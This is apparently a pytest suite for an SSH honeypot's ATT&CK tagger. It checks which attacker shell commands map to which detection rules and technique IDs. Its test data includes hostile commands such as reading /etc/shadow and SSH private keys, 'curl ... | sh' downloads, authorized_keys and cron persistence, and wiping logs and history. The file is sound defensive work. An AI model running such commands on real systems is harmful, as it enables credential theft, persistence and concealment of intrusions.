"""Tests for the ATT&CK tagger in honeypot/attack.py (R5.5, R5.6, R5.7).

The command rules are pure string checks, so most tests call tag_command directly. The two
authentication rules (AUTH-BRUTE, AUTH-VALID) are decided by the SSH server, so those tests
drive HoneypotServer with a fake connection and read the events off the recorder's queue.

Rule IDs and technique IDs follow design.md section 3.10.
"""

import re

import pytest
from hypothesis import given
from hypothesis import strategies as st

from honeypot.attack import (
    AUTH_BRUTE,
    AUTH_VALID,
    BRUTE_FORCE_FAILURES,
    COMMAND_RULES,
    Rule,
    detection_payload,
    tag_command,
)
from honeypot.auth import AuthPolicy
from honeypot.recorder import Recorder
from honeypot.ssh_server import MAX_FAILED_ATTEMPTS
from shared.events import EventRow, EventType
from tests.recorder_helpers import drain
from tests.test_ssh_server import (
    DEMO_PASS,
    DEMO_USER,
    LISTED_PASS,
    LISTED_USER,
    made_server,
    make_policy,
)

TECHNIQUE_ID = re.compile(r"T\d{4}(\.\d{3})?")


def matched(line: str) -> set[tuple[str, str]]:
    """(rule_id, technique_id) of every rule the line matches."""
    return {(rule.rule_id, rule.technique_id) for rule in tag_command(line)}


def rule_ids(line: str) -> list[str]:
    return [rule.rule_id for rule in tag_command(line)]


# ---------------------------------------------------------------------------
# One positive and one negative case set per rule
# ---------------------------------------------------------------------------

# (rule_id, technique_id) -> (lines that must match, lines that must not match this rule).
# A negative line may still match some other rule; only this rule is checked.
RULE_CASES: dict[tuple[str, str], tuple[list[str], list[str]]] = {
    ("DISC-SYS", "T1082"): (
        ["uname -a", "hostname", "cat /etc/os-release"],
        ["cat /etc/hostname", "cat uname.txt", "echo hostnames", "cat /etc/issue"],
    ),
    ("DISC-USER", "T1033"): (
        ["whoami", "id", "id -u"],
        ["idle", "cat identity", "echo whoamix", "cat id_rsa.txt"],
    ),
    ("DISC-ACCT", "T1087.001"): (
        ["cat /etc/passwd", "getent passwd", "getent passwd root"],
        ["cat /etc/group", "getent hosts", "passwd", "cat passwd.txt"],
    ),
    ("DISC-PROC", "T1057"): (
        ["ps", "ps aux", "ps -ef | grep ssh"],
        ["echo ps1", "cat maps", "pstree", "ls /proc"],
    ),
    ("DISC-FILE", "T1083"): (
        ["ls", "ls -la /tmp", "find / -name x"],
        ["lsof", "cat files", "echo false", "pls"],
    ),
    ("DISC-NET-CFG", "T1016"): (
        ["ifconfig", "ip a", "ip addr", "ip address show"],
        ["ip route", "ip", "ipconfig", "zip a"],
    ),
    ("DISC-NET-CONN", "T1049"): (
        ["netstat -tulpn", "ss -tln", "ss"],
        ["cat ss.txt", "class", "assert", "netstats"],
    ),
    ("CRED-DUMP", "T1003.008"): (
        ["cat /etc/shadow", "cp /etc/shadow /tmp/s", "head -n 1 /etc/shadow"],
        ["cat /etc/passwd", "cat shadow", "ls /etc"],
    ),
    ("CRED-FILE", "T1552.003"): (
        ["cat ~/.bash_history", "less /root/.bash_history", "cat .bash_history"],
        ["cat .bashrc", "history", "cat bash_history_old"],
    ),
    ("CRED-FILE", "T1552.004"): (
        ["cat ~/.ssh/id_rsa", "cat id_ed25519", "cat /root/.ssh/id_ecdsa", "cp key.pem /tmp"],
        ["cat ~/.ssh/known_hosts", "cat notes.txt", "ls .ssh", "cat pemfile"],
    ),
    ("TOOL-XFER", "T1105"): (
        ["wget http://example.com/a.sh", "curl -O http://example.com/a.sh", "tftp 10.0.0.1"],
        ["cat wget.log", "echo curly", "cat curl.txt", "ls downloads"],
    ),
    ("PERSIST-CRON", "T1053.003"): (
        [
            "crontab -e",
            "crontab -l",
            "echo '* * * * * x' > /etc/cron.d/job",
            "echo x >> /etc/crontab",
        ],
        ["cat /etc/crontab", "ls /etc/cron.d", "echo x > /tmp/cron", "echo /etc/cron.d > /tmp/n"],
    ),
    ("PERSIST-KEYS", "T1098.004"): (
        [
            "echo ssh-rsa AAA >> ~/.ssh/authorized_keys",
            "cat key.pub > /root/.ssh/authorized_keys",
        ],
        ["cat ~/.ssh/authorized_keys", "ls .ssh/authorized_keys", "echo authorized_keys"],
    ),
    ("PRIV-SUDO", "T1548.003"): (
        ["sudo -l", "sudo cat /etc/shadow", "su root", "su -"],
        ["echo sudoku", "cat /etc/sudoers", "cat su.txt", "suspend", "sum"],
    ),
    ("DEFENSE-HIST", "T1070.003"): (
        ["history -c", "unset HISTFILE", "export HISTFILE=/dev/null", "HISTFILE=/dev/null bash"],
        ["history", "history | tail", "cat ~/.bash_history", "echo histfile"],
    ),
    ("DEFENSE-LOGS", "T1070.002"): (
        [
            "rm /var/log/auth.log",
            "rm -rf /var/log/*",
            "truncate -s 0 /var/log/syslog",
            "shred /var/log/auth.log",
            "> /var/log/syslog",
            "cat /dev/null > /var/log/auth.log",
        ],
        ["cat /var/log/auth.log", "ls /var/log/", "tail -f /var/log/syslog", "rm /tmp/x"],
    ),
}

POSITIVE = [
    pytest.param(rule, technique, line, id=f"{rule}-{technique}-{line}")
    for (rule, technique), (lines, _) in RULE_CASES.items()
    for line in lines
]
NEGATIVE = [
    pytest.param(rule, technique, line, id=f"{rule}-{technique}-{line}")
    for (rule, technique), (_, lines) in RULE_CASES.items()
    for line in lines
]


def test_r5_5_the_case_table_covers_every_command_rule():
    in_code = {(rule.rule_id, rule.technique_id) for rule in COMMAND_RULES}
    assert set(RULE_CASES) == in_code
    for key, (positives, negatives) in RULE_CASES.items():
        assert positives, key
        assert negatives, key


def test_r5_5_at_least_10_distinct_rules_exist():
    ids = {rule.rule_id for rule in COMMAND_RULES} | {AUTH_BRUTE.rule_id, AUTH_VALID.rule_id}
    assert len(ids) >= 10
    assert len(ids) == 17  # 15 command rules, counting CRED-FILE once, plus the 2 auth rules


@pytest.mark.parametrize(("rule_id", "technique_id", "line"), POSITIVE)
def test_r5_5_a_matching_line_gets_the_rules_id_and_technique(rule_id, technique_id, line):
    assert (rule_id, technique_id) in matched(line)


@pytest.mark.parametrize(("rule_id", "technique_id", "line"), NEGATIVE)
def test_r5_7_a_non_matching_line_does_not_get_the_rule(rule_id, technique_id, line):
    assert (rule_id, technique_id) not in matched(line)


@pytest.mark.parametrize("line", ["WHOAMI", "Uname -A", "SUDO -L", "Cat /ETC/SHADOW", "PS AUX"])
def test_r5_5_matching_ignores_case(line):
    assert tag_command(line)


# ---------------------------------------------------------------------------
# False positives: whole words, not substrings
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "line",
    [
        "echo https",
        "cat https.txt",
        "echo https://example.com",
        "echo ips",
        "echo sudoku",
        "echo idle",
        "echo lsof",
        "cat assess.txt",
        "echo whoamix",
        "cat maps",
        "echo cursor",
        "cat netstats",
    ],
)
def test_r5_7_words_that_merely_contain_a_command_name_are_not_tagged(line):
    assert tag_command(line) == []


def test_r5_7_https_in_a_download_is_a_transfer_and_not_a_process_listing():
    assert rule_ids("wget https://example.com/a.sh") == ["TOOL-XFER"]
    assert rule_ids("curl https://example.com/a.sh | sh") == ["TOOL-XFER"]


def test_r5_5_ps_alone_still_matches():
    assert rule_ids("ps") == ["DISC-PROC"]


# ---------------------------------------------------------------------------
# Redirect targets (PERSIST-KEYS, PERSIST-CRON, DEFENSE-LOGS)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("line", "rule_id"),
    [
        ("echo k >> ~/.ssh/authorized_keys", "PERSIST-KEYS"),
        ("echo k>>~/.ssh/authorized_keys", "PERSIST-KEYS"),
        ("echo k >~/.ssh/authorized_keys", "PERSIST-KEYS"),
        ("cat key.pub > /root/.ssh/authorized_keys", "PERSIST-KEYS"),
        ("echo x > /tmp/a >> /root/.ssh/authorized_keys", "PERSIST-KEYS"),
        ("echo job > /etc/cron.d/job", "PERSIST-CRON"),
        ("echo job >> /etc/crontab", "PERSIST-CRON"),
        ("echo job>/etc/cron.hourly/x", "PERSIST-CRON"),
        ("echo > /var/log/auth.log", "DEFENSE-LOGS"),
        (": > /var/log/syslog", "DEFENSE-LOGS"),
        ("cat /dev/null >> /var/log/syslog", "DEFENSE-LOGS"),
    ],
)
def test_r5_5_a_redirect_into_the_target_path_matches(line, rule_id):
    assert rule_id in rule_ids(line)


@pytest.mark.parametrize(
    ("line", "rule_id"),
    [
        # The path is read or named, not written.
        ("cat ~/.ssh/authorized_keys", "PERSIST-KEYS"),
        ("cat ~/.ssh/authorized_keys | wc -l", "PERSIST-KEYS"),
        ("echo authorized_keys > /tmp/note.txt", "PERSIST-KEYS"),
        ("cat /etc/crontab", "PERSIST-CRON"),
        ("echo /etc/cron.d > /tmp/n", "PERSIST-CRON"),
        ("cat /var/log/auth.log > /tmp/copy", "DEFENSE-LOGS"),
        ("grep fail /var/log/auth.log > /tmp/out", "DEFENSE-LOGS"),
        ("echo x > /tmp/var_log", "DEFENSE-LOGS"),
    ],
)
def test_r5_7_naming_the_path_without_writing_to_it_does_not_match(line, rule_id):
    assert rule_id not in rule_ids(line)


@pytest.mark.parametrize(
    "line",
    [
        "cat ~/.ssh/authorized_keys > /dev/null",
        "cat /etc/crontab > /dev/null",
        "cat /var/log/auth.log > /dev/null",
        "cat /var/log/syslog >> /dev/null",
        "grep x /var/log/auth.log 2> /dev/null",
        "echo hi > /dev/null",
        "echo hi >/dev/null",
    ],
)
def test_r5_7_redirecting_to_dev_null_does_not_count_as_a_write_to_the_path(line):
    assert tag_command(line) == []


def test_r5_5_dev_null_redirect_does_not_hide_the_rest_of_the_line():
    assert rule_ids("ls > /dev/null") == ["DISC-FILE"]
    assert rule_ids("ps aux > /dev/null 2>&1") == ["DISC-PROC"]
    # rm names the log files itself, so redirecting its errors away does not matter.
    assert rule_ids("rm /var/log/auth.log 2> /dev/null") == ["DEFENSE-LOGS"]


# ---------------------------------------------------------------------------
# Several rules at once, in table order
# ---------------------------------------------------------------------------


def test_r5_5_one_line_can_match_several_rules_in_table_order():
    assert rule_ids("sudo cat /etc/shadow") == ["CRED-DUMP", "PRIV-SUDO"]
    assert rule_ids("whoami; uname -a; ps") == ["DISC-SYS", "DISC-USER", "DISC-PROC"]


def test_r5_5_a_rule_matches_once_per_line_however_often_it_appears():
    assert rule_ids("sudo; sudo; sudo -l; su") == ["PRIV-SUDO"]
    assert rule_ids("ls; ls -la; ls /tmp") == ["DISC-FILE"]


def test_r5_5_cred_file_gives_a_different_technique_for_history_and_for_keys():
    assert matched("cat ~/.bash_history") == {("CRED-FILE", "T1552.003")}
    assert matched("cat ~/.ssh/id_rsa") == {("CRED-FILE", "T1552.004")}
    assert matched("cat ~/.bash_history ~/.ssh/id_rsa") == {
        ("CRED-FILE", "T1552.003"),
        ("CRED-FILE", "T1552.004"),
    }


# ---------------------------------------------------------------------------
# R5.7: ordinary commands get no tags
# ---------------------------------------------------------------------------

ORDINARY_COMMANDS = [
    "",
    "pwd",
    "cd /tmp",
    "cd",
    "echo hello",
    "echo hello > /tmp/out",
    "cat notes.txt",
    "cat notes.txt | wc -l",
    "mkdir work",
    "touch a",
    "cp a b",
    "mv a b",
    "rm a",
    "grep foo notes.txt",
    "head notes.txt",
    "tail -n 5 notes.txt",
    "wc -l notes.txt",
    "date",
    "clear",
    "exit",
    "history",
]


@pytest.mark.parametrize("line", ORDINARY_COMMANDS)
def test_r5_7_ordinary_commands_get_no_tags(line):
    assert tag_command(line) == []


def test_r5_7_a_list_of_ordinary_commands_gives_no_tags_at_all():
    assert [tag_command(line) for line in ORDINARY_COMMANDS] == [[]] * len(ORDINARY_COMMANDS)


# Letters that cannot spell any rule word or path marker, so nothing here may match.
@given(st.text(alphabet="xyzq0123456789 ./-_\t", max_size=200))
def test_r5_7_text_that_spells_no_rule_word_is_never_tagged(line):
    assert tag_command(line) == []


@given(st.text(max_size=300))
def test_r5_5_any_line_gives_rules_from_the_table_once_each_in_table_order(line):
    tags = tag_command(line)
    assert all(tag in COMMAND_RULES for tag in tags)
    positions = [COMMAND_RULES.index(tag) for tag in tags]
    assert positions == sorted(set(positions))
    # The two authentication rules are never decided from a command line.
    assert AUTH_BRUTE not in tags
    assert AUTH_VALID not in tags


@given(st.text(max_size=300))
def test_r5_5_tagging_is_deterministic(line):
    assert tag_command(line) == tag_command(line)


# ---------------------------------------------------------------------------
# Technique IDs and the detection payload
# ---------------------------------------------------------------------------

ALL_RULES = [*COMMAND_RULES, AUTH_BRUTE, AUTH_VALID]


@pytest.mark.parametrize("rule", ALL_RULES, ids=lambda r: f"{r.rule_id}-{r.technique_id}")
def test_r5_5_every_technique_id_has_the_attack_format(rule: Rule):
    assert TECHNIQUE_ID.fullmatch(rule.technique_id)
    assert rule.technique_name.strip() == rule.technique_name != ""
    assert re.fullmatch(r"[A-Z]+(-[A-Z]+)+", rule.rule_id)


def test_r5_5_the_authentication_rules_use_the_documented_techniques():
    assert (AUTH_BRUTE.rule_id, AUTH_BRUTE.technique_id) == ("AUTH-BRUTE", "T1110.001")
    assert (AUTH_VALID.rule_id, AUTH_VALID.technique_id) == ("AUTH-VALID", "T1078.003")
    assert BRUTE_FORCE_FAILURES == 3


@pytest.mark.parametrize("rule", ALL_RULES, ids=lambda r: f"{r.rule_id}-{r.technique_id}")
def test_r5_6_the_detection_payload_names_the_rule_technique_and_triggering_event(rule: Rule):
    payload = detection_payload(rule, 7)
    assert payload == {
        "rule_id": rule.rule_id,
        "technique_id": rule.technique_id,
        "technique_name": rule.technique_name,
        "event_seq": 7,
    }
    assert TECHNIQUE_ID.fullmatch(payload["technique_id"])


def test_r5_5_no_rule_is_listed_twice_for_the_same_technique():
    pairs = [(rule.rule_id, rule.technique_id) for rule in ALL_RULES]
    assert len(pairs) == len(set(pairs))


# ---------------------------------------------------------------------------
# Authentication rules, decided in the SSH server
# ---------------------------------------------------------------------------


@pytest.fixture(scope="module")
def policy(tmp_path_factory) -> AuthPolicy:
    return make_policy(tmp_path_factory.mktemp("attack-policy"))


def event_rows(recorder: Recorder) -> list[EventRow]:
    return [item for item in drain(recorder) if isinstance(item, EventRow)]


def detections(rows: list[EventRow]) -> list[EventRow]:
    return [row for row in rows if row.event_type is EventType.DETECTION]


def run_logins(policy: AuthPolicy, logins: list[tuple[str, str]]) -> list[EventRow]:
    recorder = Recorder()
    with made_server(policy, recorder) as (server, _conn):
        for username, password in logins:
            server.validate_password(username, password)
    return event_rows(recorder)


@pytest.mark.parametrize("failures", range(0, MAX_FAILED_ATTEMPTS + 1))
async def test_r5_5_auth_brute_fires_exactly_once_and_only_from_the_third_failure(policy, failures):
    rows = run_logins(policy, [("attacker", f"wrong{i}") for i in range(failures)])
    brute = [d for d in detections(rows) if d.payload["rule_id"] == "AUTH-BRUTE"]

    assert len(brute) == (1 if failures >= BRUTE_FORCE_FAILURES else 0)
    assert len(detections(rows)) == len(brute)
    if brute:
        attempts = [row for row in rows if row.event_type is EventType.AUTH_ATTEMPT]
        third = attempts[BRUTE_FORCE_FAILURES - 1]
        # Straight after the 3rd failed attempt, pointing at it, and nothing else in between.
        assert brute[0].seq == third.seq + 1
        assert brute[0].payload == {
            "rule_id": "AUTH-BRUTE",
            "technique_id": "T1110.001",
            "technique_name": "Brute Force: Password Guessing",
            "event_seq": third.seq,
        }


async def test_r5_5_auth_brute_counts_failures_across_usernames_in_one_connection(policy):
    rows = run_logins(policy, [("a", "x"), ("b", "y"), ("c", "z"), ("d", "w"), ("e", "v")])
    assert [d.payload["rule_id"] for d in detections(rows)] == ["AUTH-BRUTE"]


async def test_r5_5_auth_brute_starts_a_new_count_for_each_connection(policy):
    first = run_logins(policy, [("a", "x")] * 2)
    second = run_logins(policy, [("a", "x")] * 2)
    assert detections(first) == []
    assert detections(second) == []


async def test_r5_5_auth_valid_fires_for_a_listed_pair(policy):
    rows = run_logins(policy, [(LISTED_USER, LISTED_PASS)])
    success = [r for r in rows if r.event_type is EventType.AUTH_ATTEMPT]
    assert len(success) == 1
    assert [d.payload for d in detections(rows)] == [
        {
            "rule_id": "AUTH-VALID",
            "technique_id": "T1078.003",
            "technique_name": "Valid Accounts: Local Accounts",
            "event_seq": success[0].seq,
        }
    ]
    assert detections(rows)[0].seq == success[0].seq + 1


async def test_r5_5_auth_valid_does_not_fire_for_the_demo_login(policy):
    # The demo login is the owner's, so using it is not an attack.
    rows = run_logins(policy, [(DEMO_USER, DEMO_PASS)])
    assert [r.event_type for r in rows] == [EventType.CONNECT, EventType.AUTH_ATTEMPT]
    assert rows[1].payload["result"] == "success"
    assert detections(rows) == []


@pytest.mark.parametrize(
    "login",
    [
        (LISTED_USER, "not-the-password"),
        ("not-the-user", LISTED_PASS),
        (LISTED_USER, ""),
        (DEMO_USER, LISTED_PASS),
    ],
)
async def test_r5_5_auth_valid_does_not_fire_for_a_failed_login(policy, login):
    rows = run_logins(policy, [login])
    assert detections(rows) == []


async def test_r5_5_three_failures_then_a_listed_login_gives_one_of_each(policy):
    rows = run_logins(policy, [("a", "x")] * 3 + [(LISTED_USER, LISTED_PASS)])
    assert [d.payload["rule_id"] for d in detections(rows)] == ["AUTH-BRUTE", "AUTH-VALID"]
    attempts = [r for r in rows if r.event_type is EventType.AUTH_ATTEMPT]
    assert [d.payload["event_seq"] for d in detections(rows)] == [attempts[2].seq, attempts[3].seq]


async def test_r5_6_detection_events_carry_no_password_or_fingerprint(policy):
    rows = run_logins(policy, [("a", "hunter2-guess")] * 3 + [(LISTED_USER, LISTED_PASS)])
    for row in detections(rows):
        assert set(row.payload) == {"rule_id", "technique_id", "technique_name", "event_seq"}
    assert "hunter2-guess" not in repr(rows)
